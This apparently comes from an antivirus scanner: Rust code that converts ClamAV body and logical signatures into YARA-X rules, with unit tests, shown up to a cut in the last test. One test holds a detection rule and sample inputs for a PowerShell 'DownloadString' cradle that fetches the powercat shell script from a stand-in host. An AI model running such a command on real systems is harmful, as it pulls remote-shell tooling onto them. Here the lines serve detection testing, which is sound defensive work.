//! Turns ClamAV body (.ndb) and logical (.ldb) signatures into YARA-X rules, so the same single YARA pass also
//! runs ClamAV's content signatures. Only what maps exactly is converted; anything else (PCRE, byte compares,
//! normalized HTML/text targets, version info, nocase/wide hex with wildcards) is skipped, never approximated.
//! Each rule carries the ClamAV name in `meta: clam`, so findings show as "ClamAV: <name>".

/// ClamAV hex body → YARA hex string body, or None if it uses something YARA hex can't express.
pub fn hex_to_yara(sig: &str, min_bytes: usize) -> Option<String> {
    let b = sig.as_bytes();
    let (mut out, mut i, mut bytes) = (String::new(), 0, 0usize);
    let push = |out: &mut String, s: &str| { out.push_str(s); out.push(' '); };
    while i < b.len() {
        let c = b[i] as char;
        if c.is_ascii_hexdigit() || c == '?' {
            let n = *b.get(i + 1)? as char;
            if !(n.is_ascii_hexdigit() || n == '?') {
                return None;
            }
            push(&mut out, &format!("{c}{n}").to_uppercase());
            bytes += 1;
            i += 2;
        } else if c == '*' {
            push(&mut out, "[-]");
            i += 1;
        } else if c == '{' || c == '[' {
            let close = if c == '{' { '}' } else { ']' };
            let end = sig[i..].find(close)? + i;
            let body = &sig[i + 1..end];
            let jump = match body.split_once('-') {
                None => format!("[{}]", body.parse::<u32>().ok()?),
                Some(("", m)) => format!("[0-{}]", m.parse::<u32>().ok()?),
                Some((n, "")) => format!("[{}-]", n.parse::<u32>().ok()?),
                Some((n, m)) => {
                    let (n, m) = (n.parse::<u32>().ok()?, m.parse::<u32>().ok()?);
                    if n > m { return None }
                    format!("[{n}-{m}]")
                }
            };
            push(&mut out, &jump);
            i = end + 1;
        } else if c == '!' && b.get(i + 1) == Some(&b'(') && b.get(i + 4) == Some(&b')')
            && sig.get(i + 2..i + 4).is_some_and(|h| h.chars().all(|c| c.is_ascii_hexdigit())) {
            // !(XX): any byte but XX (only the single-byte form; YARA's ~ takes one byte)
            push(&mut out, &format!("~{}", sig[i + 2..i + 4].to_uppercase()));
            i += 5;
        } else if c == '(' {
            let end = sig[i..].find(')')? + i;
            let alts: Option<Vec<String>> = sig[i + 1..end].split('|').map(|a| {
                if a.is_empty() || a.len() % 2 != 0 { return None }
                a.as_bytes().chunks(2).map(|p| {
                    let p = std::str::from_utf8(p).ok()?;
                    p.chars().all(|c| c.is_ascii_hexdigit() || c == '?').then(|| p.to_uppercase())
                }).collect::<Option<Vec<_>>>().map(|v| v.join(" "))
            }).collect();
            push(&mut out, &format!("( {} )", alts?.join(" | ")));
            bytes += 1;
            i = end + 1;
        } else {
            return None; // !(..) negation, (B)/(L) anchors, anything unknown
        }
    }
    // floating patterns need enough bytes to search fast and not match by chance; anchored ones may be short
    (bytes >= min_bytes && !out.starts_with('[') && !out.trim_end().ends_with(']')).then(|| out.trim_end().to_string())
}

/// Hex with ClamAV modifiers (i nocase, w wide, a ascii too, f fullword) → YARA text string, or a regex when it
/// has gaps.
fn text_string(hex: &str, mods: &str, min: usize) -> Option<String> {
    // fixed bytes, ?? and {n}/{n-m}/{-m}/{n-} gaps; gaps turn the text string into a regex
    let (b, mut body, mut i, mut bytes, mut gaps) = (hex.as_bytes(), String::new(), 0, 0usize, false);
    while i < b.len() {
        if b[i] == b'{' {
            let end = hex[i..].find('}')? + i;
            let (lo, hi) = hex[i + 1..end].split_once('-').unwrap_or((&hex[i + 1..end], &hex[i + 1..end]));
            let (lo, hi) = (if lo.is_empty() { 0 } else { lo.parse::<u32>().ok()? }, if hi.is_empty() { None } else { Some(hi.parse::<u32>().ok()?) });
            body.push_str(&match hi { Some(h) if h < lo => return None, Some(h) => format!(".{{{lo},{h}}}"), None => return None }); // open-ended gaps are slow
            gaps = true;
            i = end + 1;
        } else {
            let pair = hex.get(i..i + 2)?;
            if pair == "??" {
                body.push('.');
                gaps = true;
            } else if pair.bytes().all(|c| c.is_ascii_hexdigit()) {
                body.push_str(&format!("\\x{pair}"));
                bytes += 1;
            } else {
                return None; // nibble wildcards, alternatives, * ...
            }
            i += 2;
        }
    }
    if bytes < min || body.starts_with('.') || body.ends_with('}') || body.ends_with('.') { return None }
    let mut out = if gaps { format!("/{body}/s") } else { format!("\"{body}\"") };
    for m in mods.chars() {
        out.push_str(match m {
            'i' => " nocase",
            'w' => " wide",
            'a' => if mods.contains('w') { " ascii" } else { "" },
            'f' => " fullword",
            _ => return None,
        });
    }
    Some(out)
}

/// File-type check for a ClamAV target number, or None for targets we skip.
fn target_cond(t: &str) -> Option<&'static str> {
    Some(match t {
        "0" => "true",
        "1" => "uint16(0) == 0x5A4D",
        "2" => "uint32(0) == 0xE011CFD0",
        "6" => "uint32(0) == 0x464C457F",
        "9" => "(uint32(0) == 0xFEEDFACF or uint32(0) == 0xCFFAEDFE or uint32(0) == 0xBEBAFECA)",
        "10" => "uint32(0) == 0x46445025",
        "11" => "(uint16(0) == 0x5746 or uint16(0) == 0x5743 or uint16(0) == 0x575A)",
        "12" => "(uint32(0) == 0xBEBAFECA or uint16(0) == 0x4B50)",
        "5" => "true",
        // HTML, mail and text signatures match ClamAV-normalized text: only the copy `normalize` makes, behind NORM
        "7" => NORM_COND,
        "3" => "(uint32(0) == 0x69707300 and uint16(4) == 0x796E and uint8(6) == 0x4E and uint8(7) & 1 == 1)",
        "4" => "(uint32(0) == 0x69707300 and uint16(4) == 0x796E and uint8(6) == 0x4E and uint8(7) & 2 == 2)",
        _ => return None,
    })
}

/// Marks the normalized copy of a text file; then one byte: 1 = looks like HTML, 2 = looks like mail.
pub const NORM: &[u8] = b"\0spinyN";
const NORM_COND: &str = "(uint32(0) == 0x69707300 and uint16(4) == 0x796E and uint8(6) == 0x4E)";

/// ClamAV-style normalized text (lowercase, each whitespace run one space) behind NORM, for the HTML/mail/text
/// signatures; None for binary or big files. HTML loses its comments and has character references decoded, as in
/// ClamAV's htmlnorm; a mail also brings its decoded text parts (base64 / quoted-printable bodies).
/// shortcut: no script-escape decoding (JScript.Encode, %u and \x escapes) and no tag-stripped copy; add those if
/// HTML samples slip through.
pub fn normalize(data: &[u8], ext: &str) -> Option<Vec<u8>> {
    if data.len() > 4 << 20 || data.starts_with(b"MZ") || data[..data.len().min(4096)].contains(&0) { return None }
    let head = data[..data.len().min(1024)].to_ascii_lowercase();
    let has = |n: &[u8]| head.windows(n.len()).any(|w| w == n);
    let html = [".htm", ".html", ".hta", ".xhtml", ".svg", ".mht", ".php", ".asp", ".aspx", ".jsp"].contains(&ext)
        || has(b"<html") || has(b"<script") || has(b"<!doctype html");
    let mail = crate::mail::is_mail(data, ext);
    let mut out = NORM.to_vec();
    out.push(html as u8 | (mail as u8) << 1);
    text(&mut out, &if html { html_clean(data) } else { data.to_vec() });
    if mail {
        for p in crate::mail::parts(data).iter().filter(|p| p.name.is_none() && p.ctype.starts_with("text/")) {
            out.push(b' ');
            text(&mut out, &if p.ctype == "text/html" { html_clean(&p.body) } else { p.body.clone() });
        }
    }
    Some(out)
}

// lowercase, each whitespace run one space
fn text(out: &mut Vec<u8>, data: &[u8]) {
    let mut space = out.last() == Some(&b' ');
    for &b in data {
        let ws = b.is_ascii_whitespace() || b == 0x0b;
        if !(ws && space) { out.push(if ws { b' ' } else { b.to_ascii_lowercase() }) }
        space = ws;
    }
}

/// HTML as ClamAV's normalizer sees it before matching: comments dropped, character references decoded.
fn html_clean(data: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(data.len());
    let mut i = 0;
    while i < data.len() {
        if data[i..].starts_with(b"<!--") {
            i = data[i + 4..].windows(3).position(|w| w == b"-->").map_or(data.len(), |p| i + 4 + p + 3);
            continue;
        }
        if data[i] == b'&' && let Some((c, n)) = entity(&data[i + 1..]) {
            out.extend_from_slice(c.encode_utf8(&mut [0; 4]).as_bytes());
            i += 1 + n;
            continue;
        }
        out.push(data[i]);
        i += 1;
    }
    out
}

/// The character reference after a '&' (`#65;`, `#x41;`, `amp;`; the ';' may be missing): (char, bytes used).
fn entity(s: &[u8]) -> Option<(char, usize)> {
    let semi = |n: usize| n + (s.get(n) == Some(&b';')) as usize;
    if s.first() == Some(&b'#') {
        let hex = matches!(s.get(1), Some(b'x' | b'X'));
        let start = 1 + hex as usize;
        let digits = s[start..].iter().take_while(|c| if hex { c.is_ascii_hexdigit() } else { c.is_ascii_digit() }).count().min(8);
        if digits == 0 { return None }
        let v = u32::from_str_radix(std::str::from_utf8(&s[start..start + digits]).ok()?, if hex { 16 } else { 10 }).ok()?;
        return Some((char::from_u32(v).filter(|&c| c != '\0')?, semi(start + digits)));
    }
    let n = s.iter().take_while(|c| c.is_ascii_alphabetic()).count();
    // nbsp as a plain space, so it joins the whitespace run around it
    let c = match s[..n].to_ascii_lowercase().as_slice() {
        b"amp" => '&', b"lt" => '<', b"gt" => '>', b"quot" => '"', b"apos" => '\'', b"nbsp" => ' ', _ => return None,
    };
    Some((c, semi(n)))
}

/// A ClamAV PCRE subsig as a YARA regex; None for flags YARA lacks, or a regex with no literal run of 4+
/// characters (it would slow every scan down). Syntax YARA-X can't take fails at compile and is dropped there.
fn pcre(re: &str, flags: &str) -> Option<String> {
    let mut mods = String::new();
    for f in flags.chars() {
        match f {
            'i' | 's' => mods.push(f),
            'g' | 'r' | 'e' => {} // ClamAV's matching modes, no effect on what matches
            _ => return None,
        }
    }
    let (mut out, mut run, mut best, mut esc, mut class) = (String::new(), 0, 0, false, false);
    for c in re.chars() {
        let literal = !esc && !class && (c.is_ascii_alphanumeric() || " _-=:,<>\"'@%&#!~;".contains(c));
        if c == '/' && !esc { out.push('\\') } // the delimiter inside the regex
        out.push(c);
        if literal { run += 1; best = best.max(run) } else { run = 0 }
        // inside [...] classes and {n,m} counts nothing is a literal
        if !esc && (c == '[' || c == '{') { class = true } else if !esc && (c == ']' || c == '}') { class = false }
        esc = !esc && c == '\\';
    }
    (best >= 4).then(|| format!("/{out}/{mods}"))
}

fn quote(s: &str) -> String {
    s.replace('\\', "\\\\").replace('"', "\\\"")
}

/// Offset prefix of a subsignature ("n:", "n,m:", "EP+n:", "EOF-n:", "Sx+n:", "SL+n:", "SEx:") → YARA position test for `$s`.
fn offset_cond(off: &str, s: &str) -> Option<String> {
    if off == "*" { return Some(format!("${s}")) }
    let (base, shift) = off.split_once(',').map_or((off, None), |(a, b)| (a, Some(b)));
    let shift: u64 = match shift { Some(x) => x.parse().ok()?, None => 0 };
    let sec = |x: &str| if x == "L" { "pe.sections[pe.number_of_sections - 1]".to_string() } else { format!("pe.sections[{}]", x.parse::<u64>().unwrap_or(u64::MAX)) };
    if let Some(x) = base.strip_prefix("SE") {
        // anywhere inside that section's raw data
        if shift != 0 || x.parse::<u64>().is_err() { return None }
        let sx = sec(x);
        return Some(format!("${s} in ({sx}.raw_data_offset..{sx}.raw_data_offset + {sx}.raw_data_size)"));
    }
    let at = if let Some((x, n)) = base.strip_prefix('S').and_then(|r| r.split_once('+')) {
        if x != "L" && x.parse::<u64>().is_err() { return None }
        format!("{}.raw_data_offset + {}", sec(x), n.parse::<u64>().ok()?)
    } else if let Some(n) = base.strip_prefix("EOF-") {
        format!("filesize - {}", n.parse::<u64>().ok()?)
    } else if let Some(n) = base.strip_prefix("EP+") {
        format!("pe.entry_point + {}", n.parse::<u64>().ok()?)
    } else if let Some(n) = base.strip_prefix("EP-") {
        format!("pe.entry_point - {}", n.parse::<u64>().ok()?)
    } else {
        base.parse::<u64>().ok()?.to_string()
    };
    Some(if shift == 0 { format!("${s} at {at}") } else { format!("${s} in ({at}..{at} + {shift})") })
}

/// A weak YARA hex string (as hex_to_yara writes it; a part between jumps with no run of 3 fixed bytes) that is only wanted at offset `at`,
/// as byte tests there. As a string YARA would search the whole file for, say, "00 00" and check every hit: one
/// such ClamAV rule cost more than all other 70k rules of its part. Exact: bytes, ??, ~XX, [n] and one [a-b] jump.
fn bytes_at(y: &str, at: u64) -> Option<String> {
    let (mut run, mut best, mut weakest, mut pos) = (0, 0, u32::MAX, at);
    let (mut fixed, mut moved, mut gap) = (vec![], vec![], None);
    for t in y.split_whitespace() {
        let (byte, not) = match t.strip_prefix('~') { Some(b) => (b, true), None => (t, false) };
        if byte.len() == 2 && byte.bytes().all(|c| c.is_ascii_hexdigit()) {
            run = if not { 0 } else { run + 1 };
            best = best.max(run);
            let test = format!("uint8({pos}{}) {} 0x{byte}", if gap.is_some() { " + g" } else { "" }, if not { "!=" } else { "==" });
            if gap.is_some() { moved.push(test) } else { fixed.push(test) }
            pos += 1;
        } else if t == "??" {
            run = 0;
            pos += 1;
        } else {
            run = 0;
            let jump = t.strip_prefix('[')?.strip_suffix(']')?;
            match jump.split_once('-') {
                None => pos += jump.parse::<u64>().ok()?,
                Some((a, b)) if gap.is_none() && !b.is_empty() => {
                    let (a, b) = (a.parse::<u64>().ok()?, b.parse::<u64>().ok()?);
                    (weakest, best) = (weakest.min(best), 0); // YARA searches each part around a jump on its own
                    pos += a;
                    gap = Some(b - a);
                }
                _ => return None, // a second or open-ended jump, nibbles, alternatives: keep the string
            }
        }
    }
    if weakest.min(best) >= 3 || fixed.is_empty() && moved.is_empty() { return None }
    if let Some(n) = gap.filter(|_| !moved.is_empty()) {
        fixed.push(format!("for any g in (0..{n}): ({})", moved.join(" and ")));
    }
    Some(format!("({})", fixed.join(" and ")))
}

/// `$sK` in a condition replaced by `with` (not `$sK0`...).
fn subst(cond: &str, k: usize, with: &str) -> String {
    let var = format!("$s{k}");
    let mut out = String::new();
    let mut rest = cond;
    while let Some(i) = rest.find(&var) {
        let after = &rest[i + var.len()..];
        out.push_str(&rest[..i]);
        if after.starts_with(|c: char| c.is_ascii_digit()) { out.push_str(&var) } else { out.push_str(with) }
        rest = after;
    }
    out + rest
}

/// One .ndb line → YARA rule text.
pub fn ndb_rule(line: &str, id: usize) -> Option<String> {
    let p: Vec<&str> = line.split(':').collect();
    if p.len() < 4 { return None }
    let (name, target, off, hex) = (p[0], p[1], p[2], p[3]);
    let cond = target_cond(target)?;
    let norm = matches!(target, "3" | "4" | "7");
    if norm && off != "*" { return None } // offsets in the normalized text: not tracked
    let pos = offset_cond(off, "a")?;
    let y = hex_to_yara(hex, if off == "*" { 4 } else { 2 })?;
    if let Some(b) = off.parse::<u64>().ok().and_then(|at| bytes_at(&y, at)) {
        return Some(format!("rule clam_{id} {{ meta: clam = \"{}\" condition: {cond} and {b} }}\n", quote(name)));
    }
    Some(format!("rule {}_{id} {{ meta: clam = \"{}\" strings: $a = {{ {y} }} condition: {cond} and {pos} }}\n", if norm { "norm" } else { "clam" }, quote(name)))
}

/// Logical expression ("(0&1)|2>3", "(0|1|2)>1,2") → YARA condition over $s0..$sN.
fn expr(e: &str, n: usize) -> Option<String> {
    struct P<'a> { s: &'a [u8], i: usize, n: usize }
    impl P<'_> {
        fn peek(&self) -> Option<u8> { self.s.get(self.i).copied() }
        fn num(&mut self) -> Option<u64> {
            let st = self.i;
            while self.peek().is_some_and(|c| c.is_ascii_digit()) { self.i += 1 }
            std::str::from_utf8(&self.s[st..self.i]).ok()?.parse().ok()
        }
        // an operand with its subsigs, then an optional =N / >N / <N [,M] count modifier
        fn atom(&mut self) -> Option<String> {
            let (text, subs): (String, Vec<usize>) = if self.peek() == Some(b'(') {
                self.i += 1;
                let start = self.i;
                let inner = self.or()?;
                if self.peek() != Some(b')') { return None }
                let raw = std::str::from_utf8(&self.s[start..self.i]).ok()?.to_string();
                self.i += 1;
                let subs = raw.split(|c: char| !c.is_ascii_digit()).filter_map(|x| x.parse().ok()).collect();
                (format!("({inner})"), subs)
            } else {
                let k = self.num()? as usize;
                if k >= self.n { return None }
                (format!("$s{k}"), vec![k])
            };
            let Some(op) = self.peek().filter(|c| b"=<>".contains(c)) else { return Some(text) };
            self.i += 1;
            let count = self.num()?;
            let distinct = if self.peek() == Some(b',') { self.i += 1; Some(self.num()?) } else { None };
            let sum = subs.iter().map(|k| format!("#s{k}")).collect::<Vec<_>>().join(" + ");
            let op = match op { b'=' => "==", b'>' => ">", _ => "<" };
            let mut c = format!("({sum}) {op} {count}");
            if let Some(m) = distinct {
                let list = subs.iter().map(|k| format!("$s{k}")).collect::<Vec<_>>().join(", ");
                c = format!("({c} and {m} of ({list}))");
            }
            Some(c)
        }
        fn and(&mut self) -> Option<String> {
            let mut out = self.atom()?;
            while self.peek() == Some(b'&') { self.i += 1; out = format!("{out} and {}", self.atom()?) }
            Some(out)
        }
        fn or(&mut self) -> Option<String> {
            let mut out = self.and()?;
            while self.peek() == Some(b'|') { self.i += 1; out = format!("{out} or {}", self.and()?) }
            Some(out)
        }
    }
    let mut p = P { s: e.as_bytes(), i: 0, n };
    let out = p.or()?;
    (p.i == e.len()).then_some(out)
}

/// One .ldb line → YARA rule text.
pub fn ldb_rule(line: &str, id: usize) -> Option<String> {
    let p: Vec<&str> = line.split(';').collect();
    if p.len() < 4 { return None }
    let (name, tdb, logic, subs) = (p[0], p[1], p[2], &p[3..]);
    let mut conds = vec![];
    let norm = tdb.split(',').any(|kv| matches!(kv, "Target:3" | "Target:4" | "Target:7"));
    let (mut member, mut container) = (false, String::new());
    for kv in tdb.split(',') {
        let (k, v) = kv.split_once(':')?;
        match k {
            "Engine" => {}
            "Target" => conds.push(target_cond(v)?.to_string()),
            "FileSize" => {
                let (a, b) = v.split_once('-').unwrap_or((v, v));
                conds.push(format!("filesize >= {} and filesize <= {}", a.parse::<u64>().ok()?, b.parse::<u64>().ok()?));
            }
            "NumberOfSections" => {
                let (a, b) = v.split_once('-').unwrap_or((v, v));
                conds.push(format!("pe.number_of_sections >= {} and pe.number_of_sections <= {}", a.parse::<u64>().ok()?, b.parse::<u64>().ok()?));
            }
            // only for files inside a ZIP/OLE/mail/PDF...: these go to a set that scans archive members only, and
            // count only when the member came out of that type (meta `container`)
            "Container" if !norm => {
                member = true;
                if v != "CL_TYPE_ANY" { container = format!("container = \"{}\" ", quote(v)) }
            }
            _ => return None, // IconGroup...: needs ClamAV's context
        }
    }
    if subs.is_empty() { return None }
    let mut logic = expr(logic, subs.len())?;
    let mut strings = String::new();
    let mut positions = vec![];
    let mut triggers = vec![];
    let mut inline = vec![]; // weak subsigs at a fixed offset, tested byte by byte instead of searched for
    for (k, sub) in subs.iter().enumerate() {
        // PCRE subsig: Trigger/regex/flags, true when the regex matches and the trigger expression holds
        if let Some((trigger, rest)) = sub.split_once('/') {
            let (re, flags) = rest.rsplit_once('/')?;
            if trigger.contains(':') { return None } // a regex at an offset: not tracked
            strings.push_str(&format!("$s{k} = {} ", pcre(re, flags)?));
            triggers.push(format!("(not $s{k} or ({}))", expr(trigger, subs.len())?));
            continue;
        }
        let (sub, mods) = sub.split_once("::").unwrap_or((sub, ""));
        let (off, hex) = match sub.rsplit_once(':') { Some((o, h)) => (o, h), None => ("*", sub) };
        let min = if off == "*" { 3 } else { 2 }; // other subsigs and the logic narrow it down further
        if mods.is_empty() {
            let y = hex_to_yara(hex, min)?;
            // only where the logic doesn't count it (#sK) and a trigger can't name it
            let counted = logic.match_indices(&format!("#s{k}")).any(|(i, m)| !logic[i + m.len()..].starts_with(|c: char| c.is_ascii_digit()));
            if let Some(b) = off.parse::<u64>().ok().filter(|_| !norm && !counted && !subs.iter().any(|s| s.contains('/'))).and_then(|at| bytes_at(&y, at)) {
                inline.push((k, b));
                continue;
            }
            strings.push_str(&format!("$s{k} = {{ {y} }} "));
        } else {
            strings.push_str(&format!("$s{k} = {} ", text_string(hex, mods, min)?));
        }
        let pos = offset_cond(off, &format!("s{k}"))?;
        if pos != format!("$s{k}") { positions.push(pos) }
    }
    for (k, b) in &inline { logic = subst(&logic, *k, b) }
    if norm && !positions.is_empty() { return None } // offsets in the normalized text: not tracked
    if !positions.is_empty() {
        // anchored subsigs must match at their offset; ClamAV counts them only there
        logic = format!("({logic}) and {}", positions.join(" and "));
    }
    // shortcut: a regex whose trigger fails here fails the whole rule (ClamAV only drops that subsig): fewer
    // matches, never more
    for t in triggers { logic = format!("({logic}) and {t}") }
    conds.push(format!("({logic})"));
    let kind = if norm { "norm" } else if member { "member" } else { "clam" };
    let strings = if strings.is_empty() { strings } else { format!("strings: {strings}") };
    Some(format!("rule {kind}_{id} {{ meta: clam = \"{}\" {container}{strings}condition: {} }}\n", quote(name), conds.join(" and ")))
}

/// All convertible .ndb/.ldb signatures of main.cvd + daily.cvd as one YARA source, and how many converted.
pub fn convert(cvd_dir: &std::path::Path) -> std::io::Result<(String, usize, usize)> {
    use std::io::{Read, Seek};
    let (mut rules, mut ignored, mut total) = (vec![], std::collections::HashSet::new(), 0);
    for cvd in ["main.cvd", "daily.cvd"] {
        let mut f = std::fs::File::open(cvd_dir.join(cvd))?;
        f.seek(std::io::SeekFrom::Start(512))?;
        let mut tar = tar::Archive::new(flate2::read::GzDecoder::new(f));
        for entry in tar.entries()? {
            let mut entry = entry?;
            let kind = entry.path()?.to_string_lossy().rsplit('.').next().unwrap_or("").to_string();
            // .ndu/.ldu: PUA signatures (adware, cracks, hack tools), same formats; their "PUA." names make them suspicious
            if !["ndb", "ldb", "ndu", "ldu", "ign2"].contains(&kind.as_str()) { continue }
            let mut raw = vec![];
            entry.read_to_end(&mut raw)?;
            if kind == "ign2" {
                // signatures ClamAV has switched off (false positives)
                ignored.extend(String::from_utf8_lossy(&raw).lines().map(|l| l.trim().to_string()));
                continue;
            }
            for line in String::from_utf8_lossy(&raw).lines().filter(|l| !l.starts_with('#') && !l.trim().is_empty()) {
                total += 1;
                let rule = if kind == "ndb" || kind == "ndu" { ndb_rule(line.trim(), total) } else { ldb_rule(line.trim(), total) };
                let name = line.split([':', ';']).next().unwrap_or("");
                // PUA "Packer" rules flag any program built with some packer or linker (clean NVIDIA, OBS, Microsoft
                // DLLs in Program Files): noise, and packed code gets our own checks anyway
                if let Some(r) = rule.filter(|_| !name.starts_with("PUA.") || !name.contains(".Packer.")) {
                    rules.push((name.to_string(), r));
                }
            }
        }
    }
    rules.retain(|(name, _)| !ignored.contains(name));
    let ok = rules.len();
    Ok((rules.into_iter().fold(String::from("import \"pe\"\n"), |s, (_, r)| s + &r), ok, total))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn weak_anchored_subsigs_are_byte_tests() {
        // "00 00 ... !(00) {0-512} PE\0\0" at offset 0: searched for, "00 00" made one rule cost seconds per big file
        let rule = ldb_rule("Win.Test-3;Engine:51-255,Target:0;0&1;0:0000{58}!(00){0-512}50450000;4142434445", 1).unwrap();
        assert!(!rule.contains("$s0 =") && rule.contains("for any g in (0..512)"), "{rule}");
        let rules = yara_x::compile(rule.as_str()).unwrap();
        let hits = |d: &[u8]| yara_x::Scanner::new(&rules).scan(d).unwrap().matching_rules().count();
        let file = |lead: &[u8], gap: usize| [lead, &[0, 0], &[7; 58], &[1], &vec![9; gap], b"PE\0\0ABCDE"].concat();
        assert_eq!(hits(&file(b"", 0)), 1);
        assert_eq!(hits(&file(b"", 512)), 1);
        assert_eq!(hits(&file(b"", 513)), 0); // gap too long
        assert_eq!(hits(&file(b"x", 3)), 0); // not at offset 0
        let mut zero = file(b"", 3);
        zero[60] = 0; // the !(00) byte
        assert_eq!(hits(&zero), 0);
        // counted subsigs keep their string; strong anchored ones too
        assert!(ldb_rule("Win.Test-4;Engine:51-255,Target:0;0>1&1;0:0000;4142434445", 2).unwrap().contains("$s0 ="));
        assert!(ldb_rule("Win.Test-5;Engine:51-255,Target:0;0&1;0:4d5a9000;4142434445", 3).unwrap().contains("$s0 ="));
        let ndb = ndb_rule("Win.Test-6:0:0:4d5a{2}50", 4).unwrap();
        assert!(!ndb.contains("strings") && yara_x::compile(ndb.as_str()).is_ok(), "{ndb}");
    }

    #[test]
    fn pcre_subsigs() {
        let rule = ldb_rule(r"Win.Test-1;Engine:81-255,Target:0;0&1;446f776e6c6f6164537472696e67;0/DownloadString.{0,20}power\/cat\.ps1/i", 1).unwrap();
        let rules = yara_x::compile(rule.as_str()).unwrap();
        let hits = |d: &[u8]| yara_x::Scanner::new(&rules).scan(d).unwrap().matching_rules().count();
        assert_eq!(hits(b"(New-Object Net.WebClient).DownloadString('http://x/POWER/CAT.PS1')"), 1);
        assert_eq!(hits(b"(New-Object Net.WebClient).DownloadString('http://x/other.ps1')"), 0);
        assert_eq!(hits(b"downloadstring('http://x/power/cat.ps1')"), 0); // trigger subsig is case-sensitive
        assert!(pcre(r"[a-z]{5,30}\s=\s\d+", "").is_none()); // no solid literal: would slow every scan
        assert!(pcre("abcdef", "x").is_none());
        assert!(ldb_rule("Win.Test-2;Target:0;0&1;41414141;0:0/abcdef/", 2).is_none()); // regex at an offset
    }

    #[test]
    fn text_signatures_match_the_normalized_copy() {
        let count = |rule: Option<String>, data: &[u8]| {
            let rules = yara_x::compile(rule.unwrap().as_str()).unwrap();
            yara_x::Scanner::new(&rules).scan(data).unwrap().matching_rules().count()
        };
        let raw = b"@echo off\r\nSET   KEL=1";
        let txt = || ndb_rule("Txt.Test-1:7:*:736574206b656c3d", 1); // "set kel="
        assert_eq!(count(txt(), raw), 0);
        assert_eq!(count(txt(), &normalize(raw, ".bat").unwrap()), 1);
        // HTML-only signatures need a file that looks like HTML
        let html = || ndb_rule("Html.Test-1:3:*:736574206b656c3d", 2);
        assert_eq!(count(html(), &normalize(raw, ".bat").unwrap()), 0);
        assert_eq!(count(html(), &normalize(raw, ".html").unwrap()), 1);
        assert!(normalize(b"MZ\x90\0", ".exe").is_none());
        // HTML: comments go, character references are decoded; text files keep both as they are
        let page = b"<p>doc<!-- x -->ument&#46;wr&#x69;te(&quot;&lt;scr&#105;pt&gt;&amp &AMP;&#0; &nbsp;</p>";
        assert_eq!(&normalize(page, ".html").unwrap()[8..], "<p>document.write(\"<script>& &&#0; </p>".as_bytes());
        assert_eq!(&normalize(b"a<!--b", ".htm").unwrap()[8..], b"a");
        assert_eq!(&normalize(b"&lt;<!--x-->", ".txt").unwrap()[8..], b"&lt;<!--x-->");
        // mail: the decoded text parts follow the raw text
        let mail = b"Content-Type: text/html\r\nContent-Transfer-Encoding: base64\r\n\r\nPGI+SGk8IS0tLS0+ICZhbXA7PC9iPg==";
        let n = normalize(mail, ".eml").unwrap();
        assert_eq!(n[7], 2);
        assert!(n.ends_with(b" <b>hi &</b>"), "{}", String::from_utf8_lossy(&n));
        assert!(ndb_rule("Txt.Test-2:7:0:736574206b656c3d", 3).is_none()); // anchored: not tracked
        assert!(ldb_rule("Win.Test-1;Engine:51-255,Target:1,NumberOfSections:3-5;0;6869206869", 4).unwrap().contains("pe.number_of_sections >= 3"));
    }

    #[test]
    fn hex_syntax() {
        assert_eq!(hex_to_yara("dead??beef", 4).unwrap(), "DE AD ?? BE EF");
        assert_eq!(hex_to_yara("deadbe*ef00{4}aa{2-5}bb{-3}cc{6-}dd", 4).unwrap(), "DE AD BE [-] EF 00 [4] AA [2-5] BB [0-3] CC [6-] DD");
        assert_eq!(hex_to_yara("de(aa|bb)adbeef", 4).unwrap(), "DE ( AA | BB ) AD BE EF");
        assert_eq!(hex_to_yara("dea?ad?fbe", 4).unwrap(), "DE A? AD ?F BE");
        assert_eq!(hex_to_yara("de!(aa)adbeef", 4).unwrap(), "DE ~AA AD BE EF");
        assert!(hex_to_yara("de!(aabb)adbeef", 4).is_none());
        let r = yara_x::compile(r#"rule t { strings: $a = { DE ~AA AD BE EF } condition: $a }"#).unwrap();
        assert_eq!(yara_x::Scanner::new(&r).scan(b"\xde\xab\xad\xbe\xef").unwrap().matching_rules().count(), 1);
        assert_eq!(yara_x::Scanner::new(&r).scan(b"\xde\xaa\xad\xbe\xef").unwrap().matching_rules().count(), 0);
        assert!(hex_to_yara("deadbeef", 4).is_some());
        assert!(hex_to_yara("dead", 4).is_none()); // too short to search for anywhere
        assert!(hex_to_yara("4d5a", 2).is_some()); // fine when anchored
    }

    #[test]
    fn logic() {
        assert_eq!(expr("0&1", 2).unwrap(), "$s0 and $s1");
        assert_eq!(expr("(0|1)&2", 3).unwrap(), "($s0 or $s1) and $s2");
        assert_eq!(expr("0>2", 1).unwrap(), "(#s0) > 2");
        assert_eq!(expr("(0|1|2)>1,2", 3).unwrap(), "((#s0 + #s1 + #s2) > 1 and 2 of ($s0, $s1, $s2))");
        assert!(expr("0&3", 2).is_none()); // unknown subsig
    }

    #[test]
    fn converted_rules_compile_and_match() {
        let src = [
            "import \"pe\"",
            &ndb_rule("Test.Ndb-1:0:*:5350494e595f4e4442", 1).unwrap(),
            &ndb_rule("Test.Pe-1:1:*:5350494e595f5045", 2).unwrap(),
            &ldb_rule("Test.Ldb-1;Engine:51-255,Target:0;(0&1);414243444546;0:4d5a", 3).unwrap(),
            &ldb_rule("Test.Count-1;Engine:51-255,Target:0;0>1;58595a5758", 4).unwrap(),
            &ldb_rule("Test.Mods-1;Engine:51-255,Target:0;0&1=0;6576696c5f7374::iwa;6e6f706521::f", 5).unwrap(),
            &ndb_rule("Test.Sect-1:1:S0+2:41424344", 6).unwrap(),
            &ldb_rule("Test.Vb-1;Engine:81-255,Target:0;0&1;6d737662766d{2}2e646c6c::i;56423521", 7).unwrap(),
        ].join("\n");
        let rules = yara_x::compile(src.as_str()).unwrap();
        let mut s = yara_x::Scanner::new(&rules);
        let names = |s: &mut yara_x::Scanner, d: &[u8]| -> Vec<String> {
            s.scan(d).unwrap().matching_rules().map(|r| r.metadata().find(|(k, _)| *k == "clam").map(|(_, v)| format!("{v:?}")).unwrap()).collect()
        };
        assert_eq!(names(&mut s, b"xx SPINY_NDB xx").len(), 1);
        assert!(names(&mut s, b"xx SPINY_PE xx").is_empty()); // not a PE
        assert_eq!(names(&mut s, b"MZ SPINY_PE ABCDEF").len(), 2); // PE rule + ldb (MZ at 0 and ABCDEF)
        assert!(names(&mut s, b"x MZ ABCDEF").is_empty()); // MZ not at offset 0
        assert!(names(&mut s, b"XYZWX").is_empty());
